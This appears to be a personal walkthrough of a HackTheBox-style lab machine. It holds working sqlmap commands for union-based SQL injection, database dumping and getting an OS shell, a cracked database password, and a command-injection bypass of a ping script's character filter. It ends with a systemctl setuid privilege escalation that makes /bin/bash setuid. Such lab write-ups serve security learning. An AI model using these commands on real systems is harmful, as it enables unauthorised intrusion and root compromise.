
IP: 10.129.229.137

nmap: 
![](<images/Pasted image 20261215172629.png>)


## website

![](<images/Pasted image 20261215172734.png>)

![](<images/Pasted image 20261215172757.png>)

interesting web on port 64999


we can run some fuzzing and find a phpmyadmin endpoint 

![](<images/Pasted image 20261215173621.png>)

![](<images/Pasted image 20261215173630.png>)

attempting some defualt passwords we can see that the error tells us its a mysql database 

![](<images/Pasted image 20261215173722.png>)



we an use sqlmap to check if its vulnerable to sql injection

we can also test that the room.php?cod= is vulnerable to sqlinjection

![](<images/Pasted image 20261215180034.png>)

with the union SQL injection we can use sqlmap to dump the database

we can use --dbs to look at the databases

![](<images/Pasted image 20261215180329.png>)

notes: stay away from -a on sqlmap

dumping the entire database we can see that sqlmap found and cracked the password for user DBadmin

![](<images/Pasted image 20261215180735.png>)

DBadmin:imissyou

to better use mysql map we can use the following commands to properly enumerate and extract users

```bash
# list databases
sqlmap -u 'http://supersecurehotel.htb/room.php?cod=4*' --dbms=mysql --technique=U --union-cols=7 --dbs

# -D you use the database you want and --tables to get the tables of the database

sqlmap -u 'http://supersecurehotel.htb/room.php?cod=4*' --dbms=mysql --technique=U --union-cols=7 -D mysql --tables

# -dump to dump the table you want (i.e user)
sqlmap -u 'http://supersecurehotel.htb/room.php?cod=4*' --dbms=mysql --technique=U --union-cols=7 -D mysql -T user -dump
```

we log in now as DB admin
![](<images/Pasted image 20261215181515.png>)

we can also throw a hailmary and see if we get a shell with sqlmap using the following command

```bash
sqlmap -u 'http://supersecurehotel.htb/room.php?cod=4*' --dbms=mysql --technique=U --union-cols=7 --os-shell 
```


and we actually manage do get one

we only have a os-shell with sqlmap and that shell is known to be clunky so we hit our own listener and upgrate to a realy tty

![](<images/Pasted image 20261215182524.png>)

I ls -la home and we see our target pepper

run a basic enum we can see that we can run the following script as pepper 

![](<images/Pasted image 20261215182615.png>)


examining the script we can see that the ping command is running a os.system but it has a forbidden character list so we can get a shell by calling bash directly

```python
def exec_ping():
    forbidden = ['&', ';', '-', '`', '||', '|']
    command = input('Enter an IP: ')
    for i in forbidden:
        if i in command:
            print('Got you')
            exit()
    os.system('ping ' + command)
```

but this script is missing one character and its $ so what we can do is create a shell.sh in temp and when running the script call $(bash /tmp/shell.sh) and get a shell as pepper

![](<images/Pasted image 20261215184639.png>)

we can now create ssh keys and get a ssh connection as pepper and get the user flag

![](<images/Pasted image 20261215185008.png>)


## Privesc

using find we can find something interesting

![](<images/Pasted image 20261215190129.png>)

looking at the binaries, we can leverage systemctl with a setuid

looking at GTFObins we can modify the shell script the following 
```bash
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "chmod +s /bin/bash"
[Install]
WantedBy=multi-user.target' > $TF
```

when we run that command we can just run the following two commands

```bash
systemctl link $TF
```

```bash
systemctl enable --now $TF
```

the way I understand what thats doing is creates a tempfile in /tmp, then creates a symlink between two tmp files one in /etc/systemd/system/ and /tmp then sets another symlink between etc/systemd/system/multi-user.target.wants/tmp.gMqYeN1y2h.service and /tmp/tmp.gMqYeN1y2h.service. and that will do is set chmod +s on /bin/bash and when that s bit is set on /bin/bash we can call /bin/bash -p and "inherit" roots uid of 0 as we can see in the id line

```
uid=1000(pepper) gid=1000(pepper) euid=0(root) egid=0(root) groups=0(root),1000(pepper)
```

![](<images/Pasted image 20261215191601.png>)